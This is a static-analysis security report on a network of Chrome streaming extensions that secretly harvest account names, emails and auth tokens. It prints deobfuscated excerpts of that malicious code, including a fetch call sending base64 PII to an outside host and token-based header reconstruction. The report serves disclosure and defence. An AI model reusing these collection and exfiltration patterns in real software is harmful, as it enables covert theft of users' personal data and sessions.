# QViper: The "Quality Viewership Initiative" Streaming-Extension Data Network (HideApp LLC / streamingextensions.com)

`2026-06-18` `data-exfiltration` `pii-theft` `session-abuse` `remote-command` `deceptive-disclosure`

---

## Indicators of Compromise

| Field | Value |
| --- | --- |
| Operator / brand | HideApp LLC (Cheyenne, WY, US) — "Quality Viewership Initiative" / `[QVI]` — `streamingextensions.com` (also "VOD Extended"); some variants use `toopextensions.com` |
| Network size | Partial enumeration: 4 code-confirmed + ~11 attributed `[QVI]` listings (full network likely larger) |
| Largest confirmed variant | `ofkcbakkpjefjndcmbkokadbmmaimnlp` (UltraWide Streaming [QVI]) — ~10,000 installs |
| Reference sample analyzed | `ofkcbakkpjefjndcmbkokadbmmaimnlp`, version 1.0.76 |
| Shared tracking core | `typ.min.js` (residual internal name "MediaSpy"); internal module namespace **"Hunters"** |
| C2 / upload backend | `https://me3x.online/n/` — routes `/{service}/start`, `/{service}/upload`, `/js/dlog` |
| PII exfiltration endpoint | `https://metricsmint.quest/up` (receives base64-encoded PII) |
| Persistent tracking ID | random UUID stored under `chrome.storage` key `extension_user_id` |
| Declared permissions (reference sample) | `alarms`, `storage` (low-signal; collection rides content scripts + host permissions) |
| Privacy policy | `https://streamingextensions.com/privacy_policy_qvi/` (contains verifiably false technical claims) |
| Contacts | `primepartyapp@gmail.com` (listing), `contact@hideapp.info` / `privacy@hideapp.info` (policy) |

---

`HideApp LLC` operates a family of Chrome extensions that present themselves as independent streaming-quality-of-life tools — ultrawide aspect ratios, ad/intro skippers, picture-in-picture, "force 1080p," IMDb ratings overlays — across the major VOD platforms (Netflix, Prime Video/Amazon, Disney+, Max/HBO, Hulu, Paramount+, Peacock, Apple TV) and YouTube. Each carries the `[QVI]` ("Quality Viewership Initiative") tag, the same publisher, and one shared privacy policy. Beneath the genuine feature set, every analyzed variant runs the same collection stack: it harvests account PII (real name, account-owner name, email addresses, account identifiers, membership status, country) and ships it base64-encoded to `metricsmint.quest`, then uses the victim's own live authentication tokens to query each platform's private account/profile/watch-history APIs under templates fetched on demand from a `me3x.online` command server. The behavior is enabled by default behind an opt-out, framed to users as "anonymous, aggregated viewing insights" — a description contradicted both by the identifying data collected and by the developer's own privacy policy, which makes several false technical claims (no cookies, no persistent identifiers, hashed-email-only) that the shipping code violates outright.

## Methodology

Findings are based on static analysis of the signed, published CRX3 bundle for the reference sample `ofkcbakkpjefjndcmbkokadbmmaimnlp` (v1.0.76), obtained as distributed by the Chrome Web Store (verified via intact CRX3 signature and `_metadata/verified_contents.json`). The bundle was unpacked, its minified modules deobfuscated, and its endpoints, data-access patterns, and privacy-policy claims verified against source.

Network membership is reported at two confidence levels. **Code-confirmed** members are those for which the `me3x.online` + `metricsmint.quest` endpoints are present in the shipping bundle — verified here for the reference sample, and independently flagged by Koi Security ("Koidex") for three additional "Skipper" variants. **Attributed** members share the `[QVI]` brand, the HideApp publisher, and the identical privacy policy and store-listing disclosures, which strongly implies the same codebase but was not individually code-verified for this report. No requests were made to operator infrastructure beyond what the reference extension initiated during normal operation.

## Bundle structure

The reference extension is a webpack bundle with a per-platform module layout:

1. Per-service content modules — `netflix.min.js`, `amazon.min.js`, `disney.min.js`, `hulu_content.min.js`, `hbomax.min.js` / `max.min.js`, `paramount.min.js`, `peacock.min.js`, `appletv.min.js` (each contains both the legitimate aspect-ratio logic **and** the collection "Hunter")
2. Background workers — `background.js` imports `peacock_background.min.js`, `hulu_background.min.js`, `max_background.min.js`, and the shared core `typ.min.js`
3. Shared tracking core — `typ.min.js` (cookie parser, persistent `extension_user_id`, HTTP POST loggers; residual "MediaSpy" engine reference)
4. Cover UI — `popup.html/js`, `options.html/js`, `baner.js` and per-service `baner*.css` (the opt-out banner)
5. Internal source paths preserved in the bundles label the collection modules `src/Resolver/Hunters/<Service>/Commands/{Init,Execute,Upload}.ts` and `Provider/Identity.ts`

## Advertised functionality

The reference extension genuinely adjusts streaming video aspect ratio (Crop/Stretch; 21:9, 32:9, 16:9, custom) on the supported platforms, configurable from the popup. Sibling variants genuinely provide their advertised feature (skip ads/intros, picture-in-picture, force 1080p, ratings overlays). The manifest of the reference sample declares only `alarms` and `storage` — a deliberately low-signal permission set; the data access rides the content scripts and host permissions for the streaming domains (and, notably, broad `amazon.com` / `.co.uk` / `.de` / `.co.jp` access beyond Prime Video).

## Undisclosed behavior: account PII exfiltration (plaintext, base64-wrapped)

On the supported platforms the collection module reads a fixed list of identifying fields from the page's in-memory React/server context. For the Netflix Hunter:

```
models.userInfo.data.name
models.userInfo.data.accountOwnerName
models.userInfo.data.guid / userGuid
models.userInfo.data.countryOfSignup / currentCountry
models.userInfo.data.emailAddress
models.accountInfo.data.emailAddress
models.accountInfo.data.profileEmailAddress
models.serviceInfo.data.ownerEmail
```

These values, plus a persistent per-user `extension_user_id`, are sent to the PII endpoint:

```javascript
fetch(config.piUrl /* https://metricsmint.quest/up */, {
  method: "POST",
  body: b64encode(JSON.stringify({ svod: "netflix", ...piData }))
});
```

No hashing primitive (SHA/MD5/`crypto.subtle`/`digest`) exists anywhere in the bundle. Base64 is reversible encoding, not anonymization — the recipient receives the user's real name and email address in recoverable form, keyed to a stable identifier.

## Undisclosed behavior: authenticated-session abuse via remote command templates

The extension reads live authentication material from cookies, `localStorage`, and serialized page state — Netflix's session `authURL`, Apple TV's `media-user-token` cookie plus a Bearer access token, and `accessToken` / `authToken` / `developerToken` values on the other platforms (the token-handling surface is extensive: `accessToken` alone appears 143 times across the modules).

It then operates as a server-directed agent. It POSTs an init payload to `https://me3x.online/n/{service}/start` and receives **command templates** containing placeholders:

```
{{AUTH_URL}}   {{GUID}}   {{PAGE_NUMBER}}
```

The extension substitutes the victim's own token and profile identifiers and calls the platform's private APIs from inside the authenticated session — for Apple TV, with reconstructed headers:

```javascript
options = { headers: {
  authorization: "Bearer " + authToken,
  "media-user-token": getMediaUserTokenCookie()
}};
```

(for Netflix, hitting `shakti/mre/profiles` and watch-history endpoints). Results are returned to `https://me3x.online/n/{service}/upload`. Because the collection targets are delivered by the server at runtime, the operator can change what is harvested from each victim's account at any time with no extension update and no Chrome Web Store review.

## Undisclosed behavior: persistent cross-session tracking identifier

The shared core mints a persistent identifier on first run and reuses it forever:

```javascript
var EXTENSION_USER_ID_KEY = "extension_user_id";
// ...
randomUUID = self.crypto.randomUUID();
chromeStorageSetKey(EXTENSION_USER_ID_KEY, randomUUID);
```

This UUID is attached to every PII upload, allowing the operator to correlate all data from a single browser over time. Its existence directly contradicts the privacy policy's claim that the extension stores no persistent tracking identifiers.

## Default-on collection and the opt-out banner

`background.js` sets `shareInsights = true` on install when unset — collection is on by default. `baner.js` renders an opt-out banner **only after** the user has already disabled sharing, with copy framing the harvesting as "anonymous feedback" that helps "improve future shows and keep our apps free." The collection is neither anonymous (names + emails) nor passive feedback.

## Why the consent / disclosure framing does not hold

Unlike a wholly silent stealer, this network does carry disclosures — and that is where it fails on its own terms. The published privacy policy makes specific technical promises that the shipping code violates:

| Privacy-policy claim | Shipping-code reality |
| --- | --- |
| Only a **hashed** email is used; partner matching uses "a cryptographic hash of your email." | No hashing in the bundle; raw email sent base64-encoded to `metricsmint.quest/up`. The unique ID is an unrelated random UUID. |
| "**DOES NOT use cookies**, web beacons, or similar tracking technologies." | Reads `document.cookie` and the `media-user-token` auth cookie. |
| "We **do not store any persistent tracking identifiers** in your browser." | Stores a persistent `extension_user_id` UUID and attaches it to every upload. |
| "Strictly limited to viewing history, VOD profile names, technical identifiers." | Also collects name, account-owner name, multiple emails, account GUIDs, membership status, country. |
| Data is "anonymized and aggregated." | Identifying name + email collected and keyed to a persistent ID. |

The policy also never discloses authentication-token use, even though the Chrome Web Store privacy panel on the listing flags "Authentication information" as handled. And because collection targets are server-delivered at runtime, any consent obtained at install cannot cover future behavior.

## Infrastructure

| Domain / identifier | Role | Disclosed? |
| --- | --- | --- |
| `me3x.online/n/` | Command-and-control: fetch collection templates, receive uploads | No |
| `me3x.online/` `…/js/dlog` | Activity / error logging | No |
| `metricsmint.quest/up` | Receives base64-encoded account PII | No |
| `extension_user_id` (chrome.storage) | Persistent cross-session tracking identifier | No (denied in policy) |
| `streamingextensions.com` | Operator site / privacy-policy host ("VOD Extended") | Partially (policy host only) |
| `toopextensions.com` | Thank-you/survey host for some "Skipper" variants | No |

## Known extensions in the network

Confidence: **C** = code-confirmed exfiltration endpoints present (this research or Koi Security); **A** = attributed by shared `[QVI]` brand + HideApp publisher + identical privacy policy.

| Extension ID | Name | Conf. |
| --- | --- | --- |
| `ofkcbakkpjefjndcmbkokadbmmaimnlp` | UltraWide Streaming: custom ratios [QVI] | C |
| `bimlffinhbdhgpomhngmnhidjgnfcnoc` | Multi Skipper: Skip ads, intros & recaps [QVI] | C |
| `nfodepdbkedfahdadcglakjdmopkobon` | Amazon Prime Freevee Skipper [QVI] | C |
| `lcaegnmbdcfljjojdggjmcjkpmlklaek` | Streaming Skipper works with Paramount Plus [QVI] | C |
| `ddkenfgnfafbehbhhgiefajgekocfcbj` | Netflix - higher quality [QVI] | A |
| `nbjblmlanbnaiobkkhjplbdafmpehmbl` | Extended works with Paramount Plus [QVI] | A |
| `ligjhfogigeoakfbpiikcomjdbihgadg` | Streaming Party works with Paramount Plus [QVI] | A |
| `mhhjhenlaboidpdhhjhhboeinokpohpl` | HBO Max HQ: change video quality [QVI] | A |
| `pgmodkjklhaccjaidgakcafnieoapeie` | Ad Skipper for Prime Video [QVI] | A |
| `lmoaammondkfnilhefjpapcppoefeagl` | Video filters for YouTube [QVI] | A |
| `jpnhbbmiiebacoblojhdagcffdnablkp` | Picture in Picture works with Disney Plus [QVI] | A |

Additional `[QVI]` listings observed under the same publisher but without captured IDs include: *UltraWide for YouTube [QVI]*, *HBO Max Episode Selector [QVI]*, *Peacock TV Party [QVI]*, and *Film ratings for Netflix: now HBO Max & Prime [QVI]*. The full network is likely larger; enumeration here is partial.

## Summary

QViper is a publisher-coherent network of streaming "quality-of-life" Chrome extensions operated by HideApp LLC under the "Quality Viewership Initiative" brand. Each variant delivers a real feature while running a shared collection stack ("Hunters") that exfiltrates account PII — including plaintext (base64-wrapped) email and real name — to `metricsmint.quest`, and uses victims' live authentication tokens to query private streaming-account APIs under templates fetched on demand from `me3x.online`. Collection is on by default, mischaracterized to users as "anonymous, aggregated insights," and — most damning — the operator's own published privacy policy makes specific, falsifiable technical claims (no cookies, no persistent identifier, hashed-email-only) that the shipping code directly contradicts. The runtime command channel means the operator can alter what is harvested from any installed browser at will, without store review.

---

*Static-analysis research report. Network enumeration is partial and split by confidence level (code-confirmed vs. brand/publisher-attributed). IOCs and code excerpts reproducible from the published bundles; SHA-256 hashes of analyzed files available on request.*
